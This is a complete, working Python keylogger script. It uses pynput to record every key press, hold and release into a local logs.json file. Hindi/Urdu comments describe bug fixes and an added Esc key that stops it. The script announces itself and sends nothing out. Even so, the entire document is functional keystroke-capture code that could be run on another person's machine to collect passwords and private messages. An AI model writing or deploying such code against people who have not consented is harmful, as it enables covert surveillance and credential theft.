from pynput import keyboard
import json

key_list = []
x = False
key_strokes=""

def update_json_file(key_list):
    with open('logs.json', '+wb') as key_log:
        key_list_bytes = json.dumps(key_list).encode()
        key_log.write(key_list_bytes)

def on_press(key):
    global x, key_list
    if x == False:
        key_list.append(
            {'Pressed': f'{key}'}
        )
        x = True
    elif x == True:   # FIX 1: Yahan pehle 'if' tha, jisse ek hi press par 'Pressed' aur 'Held' dono log ho rahe the. Ise 'elif' kar diya hai.
        key_list.append(
            {'Held': f'{key}'}
        )
    update_json_file(key_list)

def on_release(key):
    global x, key_list, key_strokes
    key_list.append(
        {'Released': f'{key}'}
    )
    if x == True:
        x = False
    update_json_file(key_list)
    
    # FIX 2: MISSING PART ADDED - Keylogger ko band karne ka tareeka.
    if key == keyboard.Key.esc:
        print("\n[!] Program Stopped. Logs saved.")
        return False

print("[+] Running Keylogger successfully!\n[!] Saving the key logs in 'logs.json'")
print("[!] Press 'Esc' to stop.")

with keyboard.Listener(
    on_press=on_press,
    on_release=on_release) as listener:
    listener.join()